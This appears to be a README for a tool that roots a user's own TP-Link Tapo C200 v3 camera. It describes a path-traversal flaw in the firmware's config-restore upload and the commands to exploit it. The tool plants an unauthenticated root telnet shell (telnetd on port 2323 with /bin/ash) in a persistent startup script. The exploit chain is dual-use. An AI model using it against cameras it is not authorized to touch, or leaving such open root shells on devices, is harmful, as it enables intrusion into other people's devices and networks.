# Tapo C200 v3 Persistent Root

Persistent root telnet access for your own TP-Link Tapo C200 v3 camera.

This script logs in with your normal Tapo credentials, uploads a C200 v3-compatible encrypted restore bundle, writes a C200 v3 `loadSensor` startup helper with a root telnet block, and opens telnet as `root`.

This was validated against Tapo C200 v3 firmware in QEMU. The login path, restore crypto, and `upload_conf` file-write behavior were tested against the firmware; physical-camera confirmation is still pending.

## How It Gets Root

This root path is based on the C200 v3 config restore importer in the stock firmware. The importer accepts restore paths that begin with `/etc/config/`, but it does not safely normalize `..` before writing the restored files.

The vulnerable path is useful because the restore operation can write outside `/etc/config`, including files that are later executed by root during startup.

The chain is:

1. The script logs in to the camera using valid Tapo credentials.
2. It downloads the current config, when possible, to recover `device_info.info.device_name`.
3. It builds a C200 v3 restore bundle with paths that begin with `/etc/config/../../`.
4. It encrypts the bundle with the firmware's C200 v3 config format.
5. It uploads the encrypted bundle to `/admin/system/upload_conf`.
6. The firmware decrypts the bundle and writes the staged files outside `/etc/config`.
7. On the next boot, `/etc/init.d/cet` runs the staged `/data/cfg/loadSensor` script as root.

The recommended `--payload both` stager writes:

```text
/data/core_dump_debug
/data/cfg/loadSensor
```

`/data/core_dump_debug` enables the firmware's stock telnet path. `/data/cfg/loadSensor` is the persistent loader that CET runs during normal sensor startup.

The script uses the bundled C200 v3 stock `/data/cfg/loadSensor` body, inserts this marked block near the top, and writes the merged file back:

```sh
# C200_ROOT_STAGE_BEGIN
/usr/sbin/telnetd -p 2323 -l /bin/ash
# C200_ROOT_STAGE_END
```

After that block runs, the original loader body continues normally. Because `/data/cfg/loadSensor` is stored in persistent storage, root telnet should return after future reboots while the marked block remains.

## Files

The release is intentionally small:

```text
tapo_c200_restore_telnet_stage.py
```

That is all the script needs. It is self-contained, has no local package imports, has no hard-coded local paths, and uses no third-party Python dependencies.

Do not upload firmware dumps, extracted filesystems, QEMU workdirs, generated payloads, private keys, or analysis scratch files.

## Requirements

- Python 3.10 or newer
- Camera and computer on the same local network
- Your Tapo username and password
- A way to reboot or power-cycle the camera after upload
- Telnet or `nc` for manual shell access

## Run

Windows:

```powershell
py .\tapo_c200_restore_telnet_stage.py --payload both --probe --verify-root-login
```

Linux/macOS:

```sh
python3 ./tapo_c200_restore_telnet_stage.py --payload both --probe --verify-root-login
```

The script will ask for:

```text
Camera IP/host:
Tapo password:
```

After upload, reboot or power-cycle the camera from the app or power plug.

When telnet opens, the script runs `id`. Root access is confirmed when the output contains:

```text
uid=0
```

Manual login after reboot:

```sh
telnet 192.168.1.50 2323
id
```

Port `2323` should drop directly into `/bin/ash` as root.

## Common Options

```sh
python3 ./tapo_c200_restore_telnet_stage.py --host 192.168.1.50 --user admin --payload both
```

Useful flags:

| Option | Description |
| --- | --- |
| `--host <ip>` | Camera IP address. Must be a private/local address. |
| `--user <name>` | Tapo username. Default: `admin`. |
| `--payload marker` | Write only `/data/core_dump_debug` for stock telnet testing. |
| `--payload shell` | Merge the telnet block into `/data/cfg/loadSensor` for persistent telnet on port `2323`. |
| `--payload both` | Write both the stock telnet marker and the merged persistent `loadSensor` root shell loader. Recommended first camera test. |
| `--base-loadsensor-file <file>` | Override the bundled C200 v3 `loadSensor` base for lab experiments. |
| `--telnet-port <port>` | Port for the high-port root shell. Default: `2323`. |
| `--probe` | Wait for the expected telnet port after upload. |
| `--probe-only` | Only check telnet; do not log in, build, or upload. |
| `--verify-root-login` | Run `id` over telnet and require `uid=0`. |
| `--open-telnet` | Open `telnet` or `nc` after the probe succeeds. |
| `--scheme http` | Force plain HTTP, useful for QEMU `uhttpd` tests. |
| `--no-upload` | Build the encrypted payload locally without touching the camera. |

The script defaults to `--scheme auto`, which tries HTTPS first and then HTTP. C200 v3 `uhttpd` expects multipart config upload, so `--upload-mode multipart` is the default.

## Troubleshooting

If the upload succeeds but no root shell opens, reboot or power-cycle the camera and probe again:

```sh
python3 ./tapo_c200_restore_telnet_stage.py --host 192.168.1.50 --payload both --probe-only --verify-root-login
```

If port `2323` opens but `id` does not return `uid=0`, connect manually and check the startup log:

```sh
cat /tmp/c200_loadSensor_stage.log
```

If login attempts are throttled, wait for the camera's countdown to expire before trying again.

If the script cannot discover the device name, pass it manually:

```sh
python3 ./tapo_c200_restore_telnet_stage.py --host 192.168.1.50 --dev-name "Tapo C200 3.0" --payload both
```

The script ships with the C200 v3 stock loader body and merges the telnet block into that. For lab experiments with a different C200 v3 loader, override the bundled base:

```sh
python3 ./tapo_c200_restore_telnet_stage.py --host 192.168.1.50 --payload both --base-loadsensor-file ./loadSensor
```

For QEMU `uhttpd` tests that listen on plain HTTP:

```sh
python3 ./tapo_c200_restore_telnet_stage.py --scheme http --host 127.0.0.1:18190 --dev-name TEST_DEVICE_NAME --skip-download --payload both
```

QEMU confirmed the restore write behavior and the merged persistent loader. QEMU may still need a MIPS `binfmt_misc` handler and `devpts` to prove the telnet pty path end-to-end.

## Cleanup

Leave `/data/cfg/loadSensor` patched if you want persistent root on port `2323`.

If you do not want stock telnet on port `23`, remove the marker:

```sh
rm -f /data/core_dump_debug
```

To remove persistent root later, remove the marked block and reboot:

```sh
sed -i '/C200_ROOT_STAGE_BEGIN/,/C200_ROOT_STAGE_END/d' /data/cfg/loadSensor
reboot
```

## Notes

- Use this only on cameras you own or are authorized to administer.
- Validated against Tapo C200 v3 firmware in QEMU; physical camera testing is still pending.
- The script refuses non-private targets unless `--allow-non-private` is passed.
- Some C200 v3 firmware advertises legacy login types `1` and `2`; the script uses SHA-256 hash login when nonce login is unavailable.
- Authenticated reboot uses `securePassthrough`; if the camera only offers legacy hash login, reboot or power-cycle from the app.
- Keep the camera off untrusted networks while telnet is running.

## Credits

This C200 v3 path came from local firmware analysis of the config restore importer, CET startup scripts, and `uhttpd` upload handler.

The README layout intentionally mirrors the companion C120 project:

- [Tapo C120 RCE](https://github.com/Ripthulhu/Tapo-C120-RCE)
